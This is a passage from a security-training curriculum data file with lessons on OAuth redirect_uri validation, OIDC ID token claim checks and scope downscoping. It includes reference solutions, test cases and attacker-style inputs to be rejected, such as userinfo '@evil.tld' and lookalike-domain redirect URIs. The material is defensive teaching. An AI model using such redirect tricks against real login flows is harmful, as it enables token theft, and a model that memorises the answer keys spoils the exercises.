          modelAnswer: "<p>If your registered <code>/callback</code> endpoint reads <code>?returnTo=https://evil.com</code> after login, or if <code>redirect_uri</code> permits path traversal toward a marketing open-redirect route, browsers forward URL fragments or Referer headers straight to <code>evil.com</code>. Always pair strict exact IdP <code>redirect_uri</code> registration with relative-only post-login redirects and <code>Referrer-Policy: no-referrer</code>.</p>"
        },
        {
          targetFirms: "Google, Microsoft",
          question: "How does OAuth 2.0 RFC 8252 handle native mobile/desktop localhost redirect URIs when exact ephemeral ports cannot be known at registration time?",
          whatInterviewerExpects: "RFC 8252 §7.3 allows ephemeral dynamic ports ONLY for loopback IP literals (<code>http://127.0.0.1:&lt;port&gt;/callback</code> or <code>[::1]</code>), never for arbitrary hostnames or production HTTPS callbacks.",
          trapToAvoid: "Allowing dynamic ports on production <code>https://</code> domains or trusting <code>localhost</code> DNS resolution blindly.",
          modelAnswer: "<p>Per <strong>RFC 8252</strong> for native desktop/CLI apps, Authorization Servers may ignore only the port component strictly for loopback IP literals (<code>127.0.0.1</code> / <code>[::1]</code>) while still enforcing exact scheme, host, and path—combined with mandatory PKCE S256.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>validateOAuthRedirectUri(registeredUris, requestedUri)</code>.</p>
<ul>
  <li>Parse <code>requestedUri</code> safely (reject empty strings, whitespace, control characters, <code>#</code> fragments, <code>@</code> in authority, or <code>/..</code> / <code>/.</code> path segments).</li>
  <li>Enforce scheme: only <code>https://</code> OR exact loopback <code>http://localhost[:port]/...</code> / <code>http://127.0.0.1[:port]/...</code> allowed.</li>
  <li>Verify exact string membership inside <code>registeredUris</code> (no prefix matching, no wildcards!).</li>
  <li>Return <code>{ allowed: true, reason: 'EXACT_MATCH' }</code> on pass, or <code>{ allowed: false, reason: 'UNSAFE_URI_STRUCTURE' | 'INSECURE_SCHEME' | 'URI_NOT_REGISTERED' }</code>.</li>
</ul>`,
      functionName: 'validateOAuthRedirectUri',
      starterCode: `/**
 * @param {string[]} registeredUris
 * @param {string} requestedUri
 */
function validateOAuthRedirectUri(registeredUris, requestedUri) {
  // Implement strict RFC 9700 redirect_uri validation
}`,
      referenceSolution: `function validateOAuthRedirectUri(registeredUris, requestedUri) {
  if (typeof requestedUri !== 'string' || !requestedUri || /[\\s\\r\\n#]/.test(requestedUri)) {
    return { allowed: false, reason: 'UNSAFE_URI_STRUCTURE' };
  }
  const schemeMatch = requestedUri.match(/^(https?):\\/\\/([^/?#]+)(\\/[^?#]*)?(\\?.*)?$/i);
  if (!schemeMatch) {
    return { allowed: false, reason: 'UNSAFE_URI_STRUCTURE' };
  }
  const scheme = schemeMatch[1].toLowerCase();
  const authority = schemeMatch[2];
  const pathPart = schemeMatch[3] || '';

  if (authority.includes('@') || pathPart.includes('/../') || pathPart.endsWith('/..') || pathPart.includes('/./')) {
    return { allowed: false, reason: 'UNSAFE_URI_STRUCTURE' };
  }

  if (scheme === 'http') {
    const hostOnly = authority.split(':')[0].toLowerCase();
    if (hostOnly !== 'localhost' && hostOnly !== '127.0.0.1') {
      return { allowed: false, reason: 'INSECURE_SCHEME' };
    }
  }

  const list = Array.isArray(registeredUris) ? registeredUris : [];
  for (const reg of list) {
    if (reg === requestedUri) {
      return { allowed: true, reason: 'EXACT_MATCH' };
    }
  }
  return { allowed: false, reason: 'URI_NOT_REGISTERED' };
}`,
      hints: [
        'Reject <code>#</code> fragments, whitespace, <code>@</code> inside authority (userinfo attack), and dot segments (<code>/../</code>) before allowlist lookup.',
        'Use strict <code>===</code> against <code>registeredUris</code>—never <code>startsWith</code>.'
      ],
      tests: [
        {
          description: 'Approves exact HTTPS registered redirect URI match',
          input: [['https://app.nexustrade.io/oauth/cb'], 'https://app.nexustrade.io/oauth/cb'],
          expected: { allowed: true, reason: 'EXACT_MATCH' }
        },
        {
          description: 'Blocks @ userinfo authority trick targeting evil host',
          input: [['https://app.nexustrade.io/oauth/cb'], 'https://app.nexustrade.io@evil.tld/oauth/cb'],
          expected: { allowed: false, reason: 'UNSAFE_URI_STRUCTURE' }
        },
        {
          description: 'Blocks prefix-lookalike unregistered attacker domain and insecure http',
          input: [['https://app.nexustrade.io/oauth/cb'], 'https://app.nexustrade.io.evil.tld/oauth/cb'],
          expected: { allowed: false, reason: 'URI_NOT_REGISTERED' }
        }
      ]
    },
    {
      id: 'sec-21',
      title: 'OIDC ID Token Claims, `at_hash` Binding & `acr` MFA Guard',
      tier: 'Tier 3: OAuth 2.0, OIDC, PKCE & Identity Federation',
      difficulty: 'Hard',
      xp: 175,
      conceptExplanation: `<h4>Binding Access Tokens, Multi-Audience <code>azp</code>, and Authentication Context (<code>acr</code>)</h4>
<p>Validating an OpenID Connect ID Token requires deeper semantic checks beyond signature + <code>exp</code>:</p>
<ul>
  <li><strong>Multi-Audience <code>azp</code> Rule (OIDC Core §3.1.3.7):</strong> If <code>aud</code> is an array containing multiple client IDs, you MUST verify <code>claims.azp === expectedClientId</code> (Authorized Party) so an ID Token minted for another client cannot be replayed against yours.</li>
  <li><strong><code>at_hash</code> Access Token Binding:</strong> OIDC computes <code>at_hash = BASE64URL(leftHalf(SHA256(accessToken)))</code> (first 16 bytes for HS256/RS256) to prove the ID token and access token were minted together.</li>
  <li><strong><code>acr</code> Step-Up Context:</strong> Ensures the session actually completed MFA (e.g. <code>acrRank >= minAcrRank</code>) rather than silent cookie SSO!</li>
</ul>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Checking OIDC acr & nonce Claims Before Sensitive Microflows',
        explanation: 'High-value Mendix banking flows should verify both tenant role membership and OIDC acr (Authentication Context Class Reference) to enforce hardware MFA before approving wire transfers.'
      },
      interviewQuestion: {
        targetFirms: 'Microsoft Entra, Google Cloud IAM, Okta, Ping Identity',
        question: 'In OpenID Connect, when is the azp (Authorized Party) claim mandatory to check, and how is at_hash mathematically computed?',
        whatInterviewerExpects: 'When aud is an array or contains multiple audiences, azp must equal the relying party client_id; for SHA-256 algs, at_hash is Base64URL encoding of the left-most 128 bits (16 bytes) of SHA-256(ASCII(access_token)).',
        trapToAvoid: 'Checking aud.includes(clientId) without validating azp, or hashing the entire 32 bytes for at_hash.',
        modelAnswer: '<p>Per OIDC Core §3.1.3.7, if <code>aud</code> has multiple audiences, <code>azp</code> MUST match our <code>client_id</code>. Separately, <code>at_hash</code> binds an ID Token to its companion <code>access_token</code> by taking the left half (first 16 bytes for SHA-256) of <code>SHA256(access_token)</code> and Base64URL-encoding those 16 bytes.</p>'
      },
      beginnerGuide: [
        "<h4>Why OIDC ID Token Binding &amp; <code>acr</code> Guards Exist</h4>",
        "<p>OpenID Connect (OIDC) layers user identity on top of OAuth 2.0 by returning a signed <strong>ID Token</strong> alongside the <strong>Access Token</strong>. Verifying only the JWT signature and <code>exp</code> is not enough! What if an ID token lists three apps in <code>aud</code>? What if an attacker swaps a lower-privileged Access Token next to a valid ID Token? Or what if a user logged in with password-only when a wire transfer requires hardware MFA?</p>",
        "<h4>Real-World Exploits Without Deep OIDC Claim Checks</h4>",
        "<ul>",
        "  <li><strong>Access Token Substitution:</strong> Without checking <code>at_hash</code> (in hybrid/implicit responses), an attacker can swap a stolen weak access token alongside a legitimate user's ID token.</li>",
        "  <li><strong>Multi-App Token Confusion:</strong> Without checking <code>azp</code> (Authorized Party) when <code>aud</code> is an array, tokens issued to a sibling app can impersonate the client.</li>",
        "  <li><strong>MFA Downgrade:</strong> Without checking <code>acr</code> (Authentication Context Class Reference), users who authenticated with weak password-only SSO bypass step-up security on high-value operations.</li>",
        "</ul>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Validate Audience &amp; <code>azp</code>:</strong> Confirm your <code>clientId</code> is in <code>aud</code>; if <code>aud</code> is an array with &gt;1 entry, OIDC Core §3.1.3.7 mandates <code>azp === clientId</code>.</li>",
        "  <li><strong>Validate <code>at_hash</code> binding:</strong> Compute <code>SHA-256(accessToken)</code>, take the <strong>left-most 16 bytes (128 bits)</strong>, Base64URL-encode them, and compare in constant time to <code>idToken.at_hash</code>.</li>",
        "  <li><strong>Enforce <code>acr</code> step-up assurance:</strong> Require the ID token's <code>acr</code> claim to meet the route's minimum assurance level (e.g., <code>urn:mace:incommon:iap:silver</code> or <code>aal3</code> / <code>mfa</code>).</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix OIDC modules map ID Token claims (<code>email</code>, <code>sub</code>) onto <code>System.User</code> attributes. For high-risk treasury microflows, Mendix teams must inspect custom claim mappings for <code>acr</code> / <code>amr</code> and enforce step-up MFA rather than trusting any authenticated session uniformly.",
        inFullStack: "Full-stack BFF gateways inspect <code>aud</code>, <code>azp</code>, <code>at_hash</code>, <code>nonce</code>, and <code>acr</code>/<code>auth_time</code> right after signature verification before elevating session privileges.",
        mentalBridge: "A valid signature proves the IdP minted the ID token—checking <code>azp</code>, <code>at_hash</code>, and <code>acr</code> proves it was minted for THIS app, bound to THIS access token, and backed by strong MFA."
      },
      realtimeExample: {
        title: "NexusTrade Treasury Step-Up OIDC Token Validator",
        scenario: "Before unlocking institutional wire transfers on NexusTrade, the Auth BFF verifies the step-up OIDC ID Token including <code>azp</code>, <code>at_hash</code>, and <code>acr === \"aal3-webauthn\"</code>.",
        code: [
          "import crypto from 'node:crypto';",
          "",
          "export function assertTreasuryIdTokenClaims(idClaims, accessToken, clientId) {",
          "  const audList = Array.isArray(idClaims.aud) ? idClaims.aud : [idClaims.aud];",
          "  if (!audList.includes(clientId)) throw new Error('AUDIENCE_MISMATCH');",
          "  if (audList.length > 1 && idClaims.azp !== clientId) {",
          "    throw new Error('AZP_REQUIRED_FOR_MULTI_AUD');",
          "  }",
          "  if (idClaims.at_hash) {",
          "    const halfDigest = crypto.createHash('sha256').update(accessToken, 'ascii').digest().subarray(0, 16);",
          "    const expectedAtHash = halfDigest.toString('base64url');",
          "    if (expectedAtHash !== idClaims.at_hash) throw new Error('AT_HASH_MISMATCH');",
          "  }",
          "  if (idClaims.acr !== 'aal3-webauthn') {",
          "    throw new Error('STEP_UP_MFA_REQUIRED');",
          "  }",
          "}"
        ].join('\n'),
        walkthrough: "Taking <code>.subarray(0, 16)</code> computes the left-most 128 bits of the SHA-256 digest per OIDC Core §3.1.3.8, binding the access token cryptographically to the ID token while <code>acr</code> guarantees hardware MFA was performed."
      },
      interviewQuestions: [
        {
          targetFirms: "Microsoft Entra, Google Cloud IAM, Okta, Ping Identity",
          question: "In OpenID Connect, when is the azp (Authorized Party) claim mandatory to check, and how is at_hash mathematically computed?",
          whatInterviewerExpects: "When aud is an array or contains multiple audiences, azp must equal the relying party client_id; for SHA-256 algs, at_hash is Base64URL encoding of the left-most 128 bits (16 bytes) of SHA-256(ASCII(access_token)).",
          trapToAvoid: "Checking aud.includes(clientId) without validating azp, or hashing the entire 32 bytes for at_hash.",
          modelAnswer: "<p>Per OIDC Core §3.1.3.7, if <code>aud</code> has multiple audiences, <code>azp</code> MUST match our <code>client_id</code>. Separately, <code>at_hash</code> binds an ID Token to its companion <code>access_token</code> by taking the left half (first 16 bytes for SHA-256) of <code>SHA256(access_token)</code> and Base64URL-encoding those 16 bytes.</p>"
        },
        {
          targetFirms: "Microsoft Entra, Google Cloud IAM, Okta",
          question: "What is the difference between <code>acr</code>, <code>amr</code>, and <code>auth_time</code> in an OIDC ID Token?",
          whatInterviewerExpects: "<code>acr</code> is the policy assurance level achieved (e.g., NIST AAL2/AAL3); <code>amr</code> lists specific authentication methods used (<code>[\"pwd\", \"hwk\"]</code>); <code>auth_time</code> is the exact timestamp when the user last actively authenticated (for <code>max_age</code> step-up checks).",
          trapToAvoid: "Confusing <code>iat</code> (when the token was issued/refreshed) with <code>auth_time</code> (when the human last proved their identity).",
          modelAnswer: "<p><code>iat</code> tells you when the JWT was minted (which updates during silent SSO), whereas <code>auth_time</code> tells you when the human actually entered credentials or touched a passkey. Meanwhile, <code>amr</code> lists the individual factors used (like <code>pwd</code>, <code>otp</code>, <code>hwk</code>), while <code>acr</code> summarizes the overall assurance tier satisfied.</p>"
        },
        {
          targetFirms: "Ping Identity, Auth0",
          question: "Why does OIDC <code>at_hash</code> use only the left-most half (16 bytes for SHA-256) instead of all 32 bytes?",
          whatInterviewerExpects: "Keeping JWT headers/payloads compact for URLs while still providing 128 bits of binding security (2^64 collision / 2^128 preimage), matching the signing hash strength.",
          trapToAvoid: "Implementing <code>at_hash</code> with the full 32-byte digest (fails against every compliant OIDC IdP like Google/Okta!).",
          modelAnswer: "<p>OIDC Core specifies taking the left-most half of the hash matching the JWS <code>alg</code> (16 bytes for <code>RS256</code>/<code>ES256</code>, 24 bytes for <code>384</code>, 32 bytes for <code>512</code>) to balance 128-bit cryptographic binding strength with compact token size.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>validateOidcIdToken(idClaims, ctx)</code> using provided helpers.</p>
<ul>
  <li><code>ctx</code>: <code>{ issuer, clientId, nonce, nowSec, accessToken, acrLevels, minAcrLevel }</code></li>
  <li>Checks in order:
    <ol>
      <li><code>idClaims.iss === ctx.issuer</code> (else <code>'ISSUER_MISMATCH'</code>) and audience match: either <code>idClaims.aud === ctx.clientId</code> OR (<code>Array.isArray(idClaims.aud) &amp;&amp; idClaims.aud.includes(ctx.clientId) &amp;&amp; idClaims.azp === ctx.clientId</code>) (else <code>'AUDIENCE_OR_AZP_MISMATCH'</code>).</li>
      <li><code>typeof idClaims.exp === 'number' &amp;&amp; ctx.nowSec &lt;= idClaims.exp</code> (else <code>'EXPIRED_ID_TOKEN'</code>).</li>
      <li><code>idClaims.nonce === ctx.nonce</code> (else <code>'NONCE_MISMATCH'</code>).</li>
      <li>If <code>idClaims.at_hash !== undefined</code> (or <code>ctx.accessToken</code> provided): compute <code>_base64UrlEncodeBytes(_sha256Bytes(_utf8Bytes(ctx.accessToken)).slice(0, 16))</code> and verify equality (else <code>'AT_HASH_MISMATCH'</code>).</li>
      <li>Lookup rank <code>ctx.acrLevels[idClaims.acr] || 0</code>; require <code>&gt;= ctx.minAcrLevel</code> (else <code>'INSUFFICIENT_ACR_MFA'</code>).</li>
    </ol>
  </li>
</ul>`,
      functionName: 'validateOidcIdToken',
      starterCode: `function _utf8Bytes(str) {
  const b = [];
  for (let i = 0; i < str.length; i++) {
    let cp = str.codePointAt(i);
    if (cp > 0xffff) i++;
    if (cp <= 0x7f) b.push(cp);
    else if (cp <= 0x7ff) b.push(0xc0 | (cp >> 6), 0x80 | (cp & 0x3f));
    else if (cp <= 0xffff) b.push(0xe0 | (cp >> 12), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
    else b.push(0xf0 | (cp >> 18), 0x80 | ((cp >> 12) & 0x3f), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
  }
  return b;
}
function _base64UrlEncodeBytes(bytes) {
  const ALPHA = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_';
  let out = '';
  for (let i = 0; i < bytes.length; i += 3) {
    const b0 = bytes[i], h1 = i + 1 < bytes.length, h2 = i + 2 < bytes.length;
    const b1 = h1 ? bytes[i + 1] : 0, b2 = h2 ? bytes[i + 2] : 0;
    const t = (b0 << 16) | (b1 << 8) | b2;
    out += ALPHA[(t >> 18) & 0x3f] + ALPHA[(t >> 12) & 0x3f];
    if (h1) out += ALPHA[(t >> 6) & 0x3f];
    if (h2) out += ALPHA[t & 0x3f];
  }
  return out;
}
function _sha256Bytes(inputBytes) {
  const K = [0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2];
  const H = [0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19];
  const rotr = (x, n) => (x >>> n) | (x << (32 - n));
  const bytes = inputBytes.slice(), bitLen = bytes.length * 8;
  bytes.push(0x80);
  while (bytes.length % 64 !== 56) bytes.push(0);
  const hi = Math.floor(bitLen / 0x100000000), lo = bitLen >>> 0;
  bytes.push((hi>>>24)&0xff,(hi>>>16)&0xff,(hi>>>8)&0xff,hi&0xff,(lo>>>24)&0xff,(lo>>>16)&0xff,(lo>>>8)&0xff,lo&0xff);
  const w = new Array(64);
  for (let off = 0; off < bytes.length; off += 64) {
    for (let i = 0; i < 16; i++) { const j = off + i*4; w[i] = ((bytes[j]<<24)|(bytes[j+1]<<16)|(bytes[j+2]<<8)|bytes[j+3])>>>0; }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i-15],7)^rotr(w[i-15],18)^(w[i-15]>>>3);
      const s1 = rotr(w[i-2],17)^rotr(w[i-2],19)^(w[i-2]>>>10);
      w[i] = (w[i-16]+s0+w[i-7]+s1)>>>0;
    }
    let [a,b,c,d,e,f,g,h] = H;
    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e,6)^rotr(e,11)^rotr(e,25), ch = (e&f)^(~e&g), t1 = (h+S1+ch+K[i]+w[i])>>>0;
      const S0 = rotr(a,2)^rotr(a,13)^rotr(a,22), maj = (a&b)^(a&c)^(b&c), t2 = (S0+maj)>>>0;
      h=g; g=f; f=e; e=(d+t1)>>>0; d=c; c=b; b=a; a=(t1+t2)>>>0;
    }
    H[0]=(H[0]+a)>>>0; H[1]=(H[1]+b)>>>0; H[2]=(H[2]+c)>>>0; H[3]=(H[3]+d)>>>0;
    H[4]=(H[4]+e)>>>0; H[5]=(H[5]+f)>>>0; H[6]=(H[6]+g)>>>0; H[7]=(H[7]+h)>>>0;
  }
  const out = [];
  for (const word of H) out.push((word>>>24)&0xff,(word>>>16)&0xff,(word>>>8)&0xff,word&0xff);
  return out;
}

/**
 * @param {Object} idClaims
 * @param {Object} ctx
 */
function validateOidcIdToken(idClaims, ctx) {
  // Implement OIDC Core ID Token validator
}`,
      referenceSolution: `function _utf8Bytes(str) {
  const b = [];
  for (let i = 0; i < str.length; i++) {
    let cp = str.codePointAt(i);
    if (cp > 0xffff) i++;
    if (cp <= 0x7f) b.push(cp);
    else if (cp <= 0x7ff) b.push(0xc0 | (cp >> 6), 0x80 | (cp & 0x3f));
    else if (cp <= 0xffff) b.push(0xe0 | (cp >> 12), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
    else b.push(0xf0 | (cp >> 18), 0x80 | ((cp >> 12) & 0x3f), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
  }
  return b;
}
function _base64UrlEncodeBytes(bytes) {
  const ALPHA = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_';
  let out = '';
  for (let i = 0; i < bytes.length; i += 3) {
    const b0 = bytes[i], h1 = i + 1 < bytes.length, h2 = i + 2 < bytes.length;
    const b1 = h1 ? bytes[i + 1] : 0, b2 = h2 ? bytes[i + 2] : 0;
    const t = (b0 << 16) | (b1 << 8) | b2;
    out += ALPHA[(t >> 18) & 0x3f] + ALPHA[(t >> 12) & 0x3f];
    if (h1) out += ALPHA[(t >> 6) & 0x3f];
    if (h2) out += ALPHA[t & 0x3f];
  }
  return out;
}
function _sha256Bytes(inputBytes) {
  const K = [0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2];
  const H = [0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19];
  const rotr = (x, n) => (x >>> n) | (x << (32 - n));
  const bytes = inputBytes.slice(), bitLen = bytes.length * 8;
  bytes.push(0x80);
  while (bytes.length % 64 !== 56) bytes.push(0);
  const hi = Math.floor(bitLen / 0x100000000), lo = bitLen >>> 0;
  bytes.push((hi>>>24)&0xff,(hi>>>16)&0xff,(hi>>>8)&0xff,hi&0xff,(lo>>>24)&0xff,(lo>>>16)&0xff,(lo>>>8)&0xff,lo&0xff);
  const w = new Array(64);
  for (let off = 0; off < bytes.length; off += 64) {
    for (let i = 0; i < 16; i++) { const j = off + i*4; w[i] = ((bytes[j]<<24)|(bytes[j+1]<<16)|(bytes[j+2]<<8)|bytes[j+3])>>>0; }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i-15],7)^rotr(w[i-15],18)^(w[i-15]>>>3);
      const s1 = rotr(w[i-2],17)^rotr(w[i-2],19)^(w[i-2]>>>10);
      w[i] = (w[i-16]+s0+w[i-7]+s1)>>>0;
    }
    let [a,b,c,d,e,f,g,h] = H;
    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e,6)^rotr(e,11)^rotr(e,25), ch = (e&f)^(~e&g), t1 = (h+S1+ch+K[i]+w[i])>>>0;
      const S0 = rotr(a,2)^rotr(a,13)^rotr(a,22), maj = (a&b)^(a&c)^(b&c), t2 = (S0+maj)>>>0;
      h=g; g=f; f=e; e=(d+t1)>>>0; d=c; c=b; b=a; a=(t1+t2)>>>0;
    }
    H[0]=(H[0]+a)>>>0; H[1]=(H[1]+b)>>>0; H[2]=(H[2]+c)>>>0; H[3]=(H[3]+d)>>>0;
    H[4]=(H[4]+e)>>>0; H[5]=(H[5]+f)>>>0; H[6]=(H[6]+g)>>>0; H[7]=(H[7]+h)>>>0;
  }
  const out = [];
  for (const word of H) out.push((word>>>24)&0xff,(word>>>16)&0xff,(word>>>8)&0xff,word&0xff);
  return out;
}

function validateOidcIdToken(idClaims, ctx) {
  if (!idClaims || idClaims.iss !== ctx.issuer) {
    return { valid: false, reason: 'ISSUER_MISMATCH' };
  }
  const audValid =
    idClaims.aud === ctx.clientId ||
    (Array.isArray(idClaims.aud) && idClaims.aud.includes(ctx.clientId) && idClaims.azp === ctx.clientId);
  if (!audValid) {
    return { valid: false, reason: 'AUDIENCE_OR_AZP_MISMATCH' };
  }
  if (typeof idClaims.exp !== 'number' || ctx.nowSec > idClaims.exp) {
    return { valid: false, reason: 'EXPIRED_ID_TOKEN' };
  }
  if (idClaims.nonce !== ctx.nonce) {
    return { valid: false, reason: 'NONCE_MISMATCH' };
  }
  if (ctx.accessToken) {
    const expectedAtHash = _base64UrlEncodeBytes(_sha256Bytes(_utf8Bytes(ctx.accessToken)).slice(0, 16));
    if (idClaims.at_hash !== expectedAtHash) {
      return { valid: false, reason: 'AT_HASH_MISMATCH' };
    }
  }
  const rank = (ctx.acrLevels && idClaims.acr && ctx.acrLevels[idClaims.acr]) || 0;
  if (rank < (ctx.minAcrLevel || 0)) {
    return { valid: false, reason: 'INSUFFICIENT_ACR_MFA' };
  }
  return { valid: true, reason: 'OK' };
}`,
      hints: [
        'When <code>aud</code> is an array, require both <code>aud.includes(ctx.clientId)</code> AND <code>idClaims.azp === ctx.clientId</code>.',
        'Compute <code>at_hash</code> by slicing the first 16 bytes of <code>_sha256Bytes(_utf8Bytes(ctx.accessToken))</code> and Base64URL-encoding.'
      ],
      tests: [
        {
          description: 'Approves valid multi-audience OIDC ID Token with azp, at_hash, and MFA acr',
          input: [
            {
              iss: 'https://id.nexustrade.io',
              aud: ['nexus-web', 'analytics-api'],
              azp: 'nexus-web',
              exp: 1700000600,
              nonce: 'n-77',
              at_hash: '99-8FI8qxP68xP26HLl-0g',
              acr: 'aal2'
            },
            {
              issuer: 'https://id.nexustrade.io',
              clientId: 'nexus-web',
              nonce: 'n-77',
              nowSec: 1700000100,
              accessToken: 'at_nexus_live_001',
              acrLevels: { aal1: 1, aal2: 2, aal3: 3 },
              minAcrLevel: 2
            }
          ],
          expected: { valid: true, reason: 'OK' }
        },
        {
          description: 'Rejects swapped access token when at_hash does not match',
          input: [
            {
              iss: 'https://id.nexustrade.io',
              aud: 'nexus-web',
              exp: 1700000600,
              nonce: 'n-77',
              at_hash: 'WRONG_HASH',
              acr: 'aal2'
            },
            {
              issuer: 'https://id.nexustrade.io',
              clientId: 'nexus-web',
              nonce: 'n-77',
              nowSec: 1700000100,
              accessToken: 'at_nexus_live_001',
              acrLevels: { aal1: 1, aal2: 2 },
              minAcrLevel: 2
            }
          ],
          expected: { valid: false, reason: 'AT_HASH_MISMATCH' }
        },
        {
          description: 'Rejects silent AAL1 SSO session when high-assurance AAL2 MFA is required',
          input: [
            {
              iss: 'https://id.nexustrade.io',
              aud: 'nexus-web',
              exp: 1700000600,
              nonce: 'n-77',
              at_hash: '99-8FI8qxP68xP26HLl-0g',
              acr: 'aal1'
            },
            {
              issuer: 'https://id.nexustrade.io',
              clientId: 'nexus-web',
              nonce: 'n-77',
              nowSec: 1700000100,
              accessToken: 'at_nexus_live_001',
              acrLevels: { aal1: 1, aal2: 2 },
              minAcrLevel: 2
            }
          ],
          expected: { valid: false, reason: 'INSUFFICIENT_ACR_MFA' }
        }
      ]
    },
    {
      id: 'sec-22',
      title: 'OAuth Scope Downscoping & Least-Privilege Intersection',
      tier: 'Tier 3: OAuth 2.0, OIDC, PKCE & Identity Federation',
      difficulty: 'Beginner',
      xp: 100,
      conceptExplanation: `<h4>Principle of Least Privilege for Sub-Service &amp; Refresh Tokens</h4>
<p>When a frontend holds a broad grant (<code>read:orders write:orders read:profile</code>) or calls a reporting worker, it should mint a <strong>downscoped token</strong> carrying only the exact minimal scopes required for that downstream task (e.g., <code>read:orders</code>). A token request must NEVER amplify permissions beyond the underlying grant, and restricted high-privilege scopes require explicit exemption.</p>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Narrowing Service-Account Scopes per REST Integration',
        explanation: 'Instead of granting one super-token Module Role across all Mendix published REST endpoints, assign task-specific minimal API scopes to each downstream integration.'
      },
      interviewQuestion: {
        targetFirms: 'Stripe, GitHub, Google Cloud, Datadog',
        question: 'How does OAuth 2.0 scope downscoping protect microservices in a breach, and what invariant must hold on refresh requests?',
        whatInterviewerExpects: 'Downscoping limits blast radius if a worker token leaks; RFC 6749 §6 mandates requested scopes on refresh MUST be a subset of the originally granted scopes (newEffective = granted ∩ requested).',
        trapToAvoid: 'Granting any requested scope without intersecting against the stored user/grant ceiling.',
        modelAnswer: '<p>Scope downscoping enforces least privilege by ensuring a compromised downstream service or tab holds only the exact permissions it needs (e.g., read-only). On refresh or downscope exchanges, the server strictly enforces <code>effective = granted ∩ requested</code>, rejecting or stripping ungranted privilege escalations.</p>'
      },
      beginnerGuide: [
        "<h4>Why OAuth Scope Downscoping Exists</h4>",
        "<p>Suppose a user signs into NexusTrade granting broad permissions: <code>orders:read orders:write profile:read billing:admin</code>. Later, the dashboard calls a background CSV report worker. If you hand that report worker a token holding <code>billing:admin</code> and <code>orders:write</code>, any bug or SSRF inside the CSV worker now has full power to place trades or drain accounts!</p>",
        "<h4>Real-World Blast Radius Reduction</h4>",
        "<p>In zero-trust microservices, tokens follow the <strong>Principle of Least Privilege</strong>: every worker or refresh request receives only the intersection of what was originally authorized AND what the specific task actually needs—while sensitive administrative scopes can be blocked entirely from delegated workers.</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Start from the authorized ceiling (<code>grantedScopes</code>):</strong> Never let a client or worker request scopes the user never granted!</li>",
        "  <li><strong>Intersect with <code>requestedScopes</code>:</strong> Keep only scopes present in BOTH <code>grantedScopes</code> and <code>requestedScopes</code>.</li>",
        "  <li><strong>Apply policy deny-lists (<code>blockedScopes</code>):</strong> Strip dangerous high-privilege scopes (like <code>admin:root</code>) even if present in both sets.</li>",
        "  <li><strong>Reject or report escalation attempts:</strong> Explicitly track denied scopes for security telemetry, and fail closed if the resulting effective scope set is empty.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix Published REST services map endpoints to coarse Module Roles. Rather than sharing one super-privileged integration account across all outbound calls, split integration permissions into minimal task-specific REST service roles.",
        inFullStack: "Full-stack OAuth gateways issue downscoped tokens via <code>effective = (granted ∩ requested) \\ blocked</code> whenever refreshing sessions or delegating work to reporting/export queues.",
